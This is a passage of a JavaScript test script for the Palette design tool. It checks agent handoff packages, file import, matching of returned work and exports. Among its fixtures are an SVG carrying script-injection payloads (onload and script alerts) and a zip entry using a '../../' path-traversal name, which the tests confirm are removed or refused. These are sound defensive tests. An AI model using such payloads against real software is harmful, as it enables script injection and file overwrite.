    ok(`${agent}: it names the exact faces and colours, and forbids substitutes`, /`Fraunces`/.test(h) && /`KaTeX_Main`/.test(h) && !/KaTeX\\_Main/.test(h) && /no substitutes/.test(h) && /`--ink` \| `#1A1A1A`/.test(h), h.match(/## Colours[\s\S]{0,300}/)?.[0]);
    ok(`${agent}: it lists what the owner approved and turned down`, /Approved by the owner, and final: “Poster”/.test(h) && /A purple gradient/.test(h));
    ok(`${agent}: it carries the designer’s own note`, /existing Next\.js site/.test(h) && /existing Next\.js site/.test(p.prompt));
    ok(`${agent}: accessibility is required, with what this design needs`, /## Accessibility \(required\)/.test(h) && /prefers-reduced-motion/.test(h) && /alternative text/.test(h) && /1 picture in the design has none yet/.test(h), h.match(/## Accessibility[\s\S]{0,900}/)?.[0]);
    ok(`${agent}: it says how to bring the work back`, /## Bringing it back to Palette/.test(h) && /data-palette-artboard/.test(h) && /PALETTE_RETURN\.md/.test(h));
    ok(`${agent}: the stack is in its instructions and prompt`, agent === 'codex' ? /Next\.js/.test(h) && /with Next\.js/.test(p.prompt) : /Match the existing project/.test(h) && /existing stack/.test(p.prompt), p.prompt);
    ok(`${agent}: a command is given only where the agent has one`, agent === 'claude-code' ? p.command === 'claude "$(cat PROMPT.md)"' : agent === 'codex' ? p.command === 'codex "$(cat PROMPT.md)"' : p.command === null, p.command);
    const src = text('SOURCE/home-page/index.html');
    ok(`${agent}: each working page is marked with its artboard, and its links point inside the package`, /data-palette-artboard="abWEB"/.test(src) && /\.\.\/\.\.\/ASSETS\/imgHERO\.png/.test(src) && !/\.\.\/assets\//.test(src) && /\.\.\/\.\.\/TOKENS\/tokens\.css/.test(src), src.slice(0, 900));
    const refs = p.files.filter((f) => typeof f.data === 'string').flatMap((f) => [...f.data.matchAll(/\(\.\.\/(?:\.\.\/)?(ASSETS|FONTS|TOKENS)\/([^)"'\s]+)/g)].map((m) => `${m[1]}/${m[2]}`));
    ok(`${agent}: every file a page refers to is in the package`, refs.every((r) => paths.includes(r)), refs.filter((r) => !paths.includes(r)));
    const man = JSON.parse(text('project-manifest.json'));
    ok(`${agent}: the manifest says its format, the agent, and every artboard`, man.format === 'palette.handoff' && man.version === 1 && man.agent.id === agent && man.artboards.length === 2 && man.artboards.every((a) => paths.includes(a.source) && paths.includes(a.preview)));
    const sumsOk = await Promise.all(p.files.filter((f) => f.path !== 'project-manifest.json').map(async (f) => man.files[f.path] === (await T.dsiAssets.sha256Hex(typeof f.data === 'string' ? enc(f.data) : f.data))));
    ok(`${agent}: every file’s checksum is in the manifest`, sumsOk.every(Boolean));
  }
  const ds = JSON.parse(packages['claude-code'].files.find((f) => f.path === 'DESIGN_SYSTEM.json').data);
  ok('the design system names where each face comes from, with its licence', ds.typography.faces.some((f) => f.family === 'KaTeX_Main' && f.source === 'project font file' && /Open Font/.test(f.licence)) && ds.typography.faces.some((f) => f.family === 'Fraunces' && /Google Fonts/.test(f.source)), ds.typography.faces);
  ok('…and the rules the owner set', ds.rules.keepFaces[0] === 'Fraunces' && ds.rules.turnedDown[0] === 'A purple gradient');
  const inter = packages.generic.files.find((f) => f.path === 'INTERACTIONS.md').data;
  ok('INTERACTIONS.md holds the animation, the hover state and the link between screens', /rise/.test(inter) && /:hover/.test(inter) && /“See the poster” goes to the artboard “Poster”/.test(inter) && /2 s long/.test(inter), inter);
  const resp = packages.generic.files.find((f) => f.path === 'RESPONSIVE_SPEC.md').data;
  ok('RESPONSIVE_SPEC.md holds the page’s own breakpoint and what changes', /max-width: 720px/.test(resp) && /grid-template-columns: 1fr/.test(resp) && /1440 px/.test(resp), resp);
  const comps = packages.generic.files.find((f) => f.path === 'COMPONENTS.md').data;
  ok('COMPONENTS.md lists the repeated card with its uses and props', /\| \[Card\]\(COMPONENTS\/Card\.tsx\) \| 3 \|/.test(comps) && /Props:/.test(comps), comps);
  // nothing that does not apply
  const still = { ...state, memory: { brief: '', decisions: [], rejected: [] }, doc: { tokens: '', artboards: [D.normalizeArtboard({ id: 'abS', name: 'Still', format: 'a4', width: 900, height: 1200, medium: 'print', html: T.elements.prepareFragment('<p style="color:#111">Quiet</p>', parse), x: 0, y: 0 })] } };
  const lean = await T.xagent.agentPackage({ agent: 'generic', stack: 'html', name: 'Quiet', state: still, artboards: ['abS'], assets: new Map(), fonts: [], previews: new Map(), parse });
  const leanPaths = lean.files.map((f) => f.path);
  ok('a design without pages, motion, parts, brief or pictures gets none of those files', !['RESPONSIVE_SPEC.md', 'INTERACTIONS.md', 'COMPONENTS.md', 'CREATIVE_BRIEF.md'].some((x) => leanPaths.includes(x)) && !leanPaths.some((x) => /^(ASSETS|PREVIEWS)\//.test(x)), leanPaths);
}

// ── 8. importing ──
let site;
console.log('=== files come in, previewed, and only what is chosen is done ===');
{
  const files = [
    { name: 'logo.png', bytes: png(64, 32, true) },
    { name: 'photo.jpg', bytes: jpeg(1200, 800) },
    { name: 'shot.webp', bytes: webp(300, 200, false) },
    { name: 'icon.svg', bytes: enc('<svg xmlns="http://www.w3.org/2000/svg" width="24" height="24" onload="alert(1)"><script>alert(2)</script><path d="M0 0h24v24H0z" fill="#e33"/></svg>') },
    { name: 'Brand-Bold.ttf', bytes: TTF },
    { name: 'deck.pdf', bytes: pdf(['Page one', 'Page two'], 'Our deck') },
    { name: 'tokens.json', bytes: enc(JSON.stringify({ color: { $type: 'color', ink: { $value: '#000000', $extensions: { 'com.socriaux': { cssVariable: '--ink' } } }, glow: { $value: '#ffee00' } } })) },
    { name: 'brief.md', bytes: enc('Make it feel like a kiln at night.') },
    { name: 'tool.exe', bytes: new Uint8Array([0x4d, 0x5a, 1, 2]) },
  ];
  site = await zipOf([
    ['site/index.html', '<html><head><link rel="stylesheet" href="style.css"></head><body><h1>Studio</h1><img src="img/a.png"></body></html>'],
    ['site/style.css', 'h1{color:#123456}'],
    ['site/img/a.png', png(10, 10)],
    ['site/../../evil.sh', '#!/bin/sh'],
  ]);
  files.push({ name: 'site.zip', bytes: site });
  const cands = await T.ximporter.analyse(files, { state, parse });
  const by = (n) => cands.find((c) => c.name === n || c.name.endsWith(`/${n}`));
  ok('every picture is read with its size and transparency', by('logo.png').image.width === 64 && by('logo.png').image.alpha === true && by('photo.jpg').image.width === 1200 && by('photo.jpg').image.alpha === false && by('shot.webp').image.height === 200, [by('logo.png').image, by('photo.jpg').image, by('shot.webp').image]);
  ok('an SVG is made safe and offered as an editable drawing', by('icon.svg').action === 'vector-artboard' && !/script|onload/.test(by('icon.svg').svg.svg) && by('icon.svg').notes.some((n) => /Made safe/.test(n)), by('icon.svg'));
  ok('a font is read with its names', by('Brand-Bold.ttf').font.family === 'KaTeX_Main' && by('Brand-Bold.ttf').font.weight === 700 && by('Brand-Bold.ttf').action === 'font', by('Brand-Bold.ttf').font);
  ok('a PDF is read with its pages and title', by('deck.pdf').pdf?.pages === 2 && by('deck.pdf').pdf.title === 'Our deck' && by('deck.pdf').pdf.chars > 5, by('deck.pdf').pdf ?? by('deck.pdf').error);
  ok('tokens show what would change, token by token', by('tokens.json').tokens.rows.find((r) => r.name === '--ink').kind === 'changed' && by('tokens.json').tokens.rows.find((r) => r.name === '--color-glow').kind === 'added', by('tokens.json').tokens.rows);
  ok('a program is refused, saying why', /Windows program|program or a script/.test(by('tool.exe').error ?? ''), by('tool.exe'));
  const page = by('site/index.html');
  ok('a page in an archive finds its stylesheet and picture', page && page.action === 'web-artboard' && /color:#123456/.test(page.web.html) && /asset:img/.test(page.web.html), page?.web?.html);
  ok('…its stylesheet is read in with it, not offered as tokens', by('site/style.css').action === null && by('site/style.css').notes.some((n) => /Read in with/.test(n)));
  ok('…its picture is kept for it', by('site/img/a.png').action === 'picture' && by('site/img/a.png').usedBy?.includes('site/index.html'));
  ok('…and the unsafe entry never came out of the archive', !cands.some((c) => /evil/.test(c.name)));
  // apply, with the PDF's pages drawn (as the browser does before applying)
  by('deck.pdf').pdf.renders = [{ page: 1, png: png(30, 20, false), width: 300, height: 200 }, { page: 2, png: png(30, 20, false), width: 300, height: 200 }];
  by('photo.jpg').action = 'picture';
  const r = await T.ximporter.applyImport(state, cands, { parse, store: storeData, now: 9000 });
  ok('nothing failed', r.failed.length === 0, r.failed);
  const st = r.state;
  ok('pictures were added', st.assets.some((a) => a.name === 'logo' && a.width === 64) && st.assets.some((a) => a.name === 'photo'));
  const boards = st.doc.artboards.map((a) => a.name);
  ok('the drawing, the logo, the PDF pages and the page became artboards', ['icon', 'logo', 'deck — page 1', 'deck — page 2', 'Studio'].every((n) => boards.some((b) => b.startsWith(n))) || ['icon', 'logo', 'deck — page 1', 'deck — page 2'].every((n) => boards.includes(n)), boards);
  const logo = st.doc.artboards.find((a) => a.name === 'logo');
  ok('a picture’s artboard is its own size', logo.width === 64 && logo.height === 32, [logo.width, logo.height]);
  const icon = st.doc.artboards.find((a) => a.name === 'icon');
  ok('a small drawing gets a usable artboard and stays a drawing', icon.width === 640 && /<svg[^>]*class="drawing"/.test(icon.html) && /viewBox="0 0 24 24"/.test(icon.html) && /<path/.test(icon.html), icon);
  ok('the font joined the project', st.fonts.some((f) => f.family === 'KaTeX_Main' && f.file === 'Brand-Bold.ttf' && /^[0-9a-f]{64}$/.test(f.sha256)));
  ok('the tokens changed as listed', /--ink: #000000/.test(st.doc.tokens) && /--color-glow: #ffee00/.test(st.doc.tokens));
  ok('the brief gained the note', /kiln at night/.test(st.memory.brief));
  ok('it is one new version; the design before it is the one before', st.versions.length === state.versions.length + 1 && st.versions.at(-2).doc.artboards.length === 2);
  ok('it is in the history', st.exchange.at(-1).dir === 'import', st.exchange);
}

console.log('=== work coming back is compared, and replaces nothing unless asked ===');
{
  const back = `<!doctype html><html data-palette-artboard="abWEB"><head><style>h1{color:red}</style></head><body><h1>Launch day, built</h1></body></html>`;
  const poster = `<!doctype html><html data-palette-artboard="abPOSTER"><body><p>Poster, built</p></body></html>`;
  const shot = png(12, 10, false);
  const cands = await T.ximporter.analyse([{ name: 'returned/home-page.html', bytes: enc(back) }, { name: 'returned/poster.html', bytes: enc(poster) }, { name: 'imgHERO.png', bytes: shot }, { name: 'returned/home-page.png', bytes: png(10, 10, false) }, { name: 'PALETTE_RETURN.md', bytes: enc('Built in Next.js. Deviation: none.') }], { state, parse });
  const by = (n) => cands.find((c) => c.name === n);
  ok('a page marked as an artboard is matched to it', by('returned/home-page.html').match?.artboard === 'abWEB' && by('returned/home-page.html').action === 'return-beside', by('returned/home-page.html').match);
  ok('…an approved artboard can only be compared beside, never replaced', by('returned/poster.html').actions.join() === 'return-beside', by('returned/poster.html').actions);
  ok('a picture named after the project’s picture is offered in its place', by('imgHERO.png').match?.asset === 'imgHERO' && by('imgHERO.png').action === 'picture-replace');
  ok('a screenshot named after an artboard is matched to it', by('returned/home-page.png').match?.artboard === 'abWEB');
  ok('the agent’s report is read as a report', by('PALETTE_RETURN.md').action === 'report');
  const beside = await T.ximporter.applyImport(state, cands, { parse, store: storeData, now: 10_000 });
  const orig = beside.state.doc.artboards.find((a) => a.id === 'abWEB');
  ok('beside: the original keeps its design (only the returned picture is swapped in)', /Launch day!/.test(orig.html) && !/built/.test(orig.html), orig.html);
  const ret = beside.state.doc.artboards.find((a) => a.name === 'Home page — returned');
  ok('…the returned page sits beside it at its size', ret && ret.width === 1440 && ret.y === orig.y && ret.x > orig.x && /Launch day, built/.test(ret.html), ret);
  ok('the picture is used in place of the original, but not on the approved poster', !beside.state.doc.artboards.find((a) => a.id === 'abWEB').html.includes('asset:imgHERO') && beside.state.doc.artboards.find((a) => a.id === 'abPOSTER').html.includes('asset:imgHERO') && beside.state.assets.some((a) => a.id === 'imgHERO'), beside.done);
  ok('it is logged as work coming back', beside.state.exchange.at(-1).dir === 'return');
  by('returned/home-page.html').action = 'return-replace';
  by('imgHERO.png').action = null;
  const replaced = await T.ximporter.applyImport(state, cands, { parse, store: storeData, now: 11_000 });
  const now = replaced.state.doc.artboards.find((a) => a.id === 'abWEB');
  ok('as the next version: the artboard shows the returned page', /Launch day, built/.test(now.html));
  ok('…and the version before still holds the original', replaced.state.versions.at(-2).doc.artboards.find((a) => a.id === 'abWEB').html === state.doc.artboards.find((a) => a.id === 'abWEB').html);
  // a bundle of this project, changed elsewhere
  const z = await JSZip.loadAsync(bundleBytes);
  const st2 = JSON.parse(await z.file('design/state.json').async('string'));
  st2.doc.artboards[0].html = st2.doc.artboards[0].html.replace('Launch day', 'Launch week');
  const changed = await T.xbundle.bundleFiles({ name: 'Halden launch', state: { ...D.normalizeDesignState({ ...st2, assets: [], fonts: [] }), assets: state.assets, fonts: state.fonts }, bytesOf, options: { conversation: false, history: false }, parse });
  const bc = await T.ximporter.analyse([{ name: 'halden.palette', bytes: await T.xarchive.writeArchive(changed.files) }], { state, parse });
  ok('a bundle of this project is compared artboard by artboard', bc[0].bundle.diff.find((d) => d.id === 'abWEB').kind === 'changed' && bc[0].bundle.diff.find((d) => d.id === 'abPOSTER').kind === 'same' && bc[0].action === 'bundle-artboards', bc[0].bundle?.diff ?? bc[0].error);
  const merged = await T.ximporter.applyImport(state, bc, { parse, store: storeData });
  ok('…its changed artboard comes in beside the original; nothing is replaced', merged.state.doc.artboards.length === 3 && merged.state.doc.artboards.some((a) => a.name === 'Home page — from the bundle' && /Launch week/.test(a.html)) && /Launch day!/.test(merged.state.doc.artboards.find((a) => a.id === 'abWEB').html), merged.state.doc.artboards.map((a) => a.name));
  bc[0].action = 'project';
  const asProject = await T.ximporter.applyImport(state, bc, { parse, store: storeData });
  ok('…or it opens as a project of its own, this one untouched', asProject.project && asProject.project.state.doc.artboards.length === 2 && asProject.state.doc === state.doc);
  // damaged files say so
  const broken = await T.ximporter.analyse([{ name: 'cut.png', bytes: png(4, 4).slice(0, 12) }, { name: 'cut.zip', bytes: site.slice(0, 40) }, { name: 'cut.pdf', bytes: enc('%PDF-1.4\n1 0 obj garbage') }], { state, parse });
  ok('a cut-off picture, archive and PDF each say what is wrong', broken.every((c) => c.error), broken.map((c) => c.error ?? c.name));
}

console.log('=== the export registry and the files that need no browser ===');
{
  const ids = T.xregistry.EXPORTS.map((e) => e.id);
  ok('every requested export is offered', ['png', 'jpeg', 'webp', 'svg', 'pdf', 'html', 'tokens-json', 'tokens-css', 'design-system', 'components', 'svg-assets', 'fonts', 'bundle', 'developer'].every((i) => ids.includes(i)));
  ok('elements can be exported as pictures, SVG and HTML', ['png', 'jpeg', 'webp', 'svg', 'html'].every((i) => T.xregistry.exportOf(i).scopes.includes('element')));
  const comp = T.xregistry.componentsDocument(state, parse, 'Halden');
  ok('components export as Palette’s component document with HTML, CSS and React', comp.json.format === 'palette.components' && comp.json.components[0].name === 'Card' && comp.files.some((f) => f.path === 'Card.tsx'));
  const back = await T.ximporter.analyse([{ name: 'components.json', bytes: enc(JSON.stringify(comp.json)) }], { state, parse });
  ok('…and come back in as a component sheet', back[0].action === 'components' && back[0].components.length === 1);
  const withDrawing = { ...state, doc: { ...state.doc, artboards: [...state.doc.artboards, D.normalizeArtboard({ id: 'abV', name: 'Mark', format: 'logo-square', width: 1024, height: 1024, medium: 'screen', html: T.elements.prepareFragment('<svg viewBox="0 0 10 10" width="100" height="100"><circle cx="5" cy="5" r="4" fill="#123"/></svg>', parse), x: 0, y: 0 })] } };
  const svgs = T.xregistry.svgAssetsOf(withDrawing, ['abV'], parse, new Map(), []);
  ok('a drawing exports as an SVG file a vector editor opens', svgs.length === 1 && /^<\?xml/.test(svgs[0].data) && /<circle/.test(svgs[0].data) && !/data-sx/.test(svgs[0].data) && /width="100"/.test(svgs[0].data), svgs[0]?.data);
  const d = T.ximporter.pixelDiff(new Uint8ClampedArray([0, 0, 0, 255, 10, 10, 10, 255]), new Uint8ClampedArray([0, 0, 0, 255, 200, 10, 10, 255]), 2, 1);
  ok('the comparison counts the pixels that differ', d.changed === 0.5 && d.heat[4] === 230);
}

console.log(`\n${pass} passed, ${fail} failed`);
process.exit(fail ? 1 : 0);
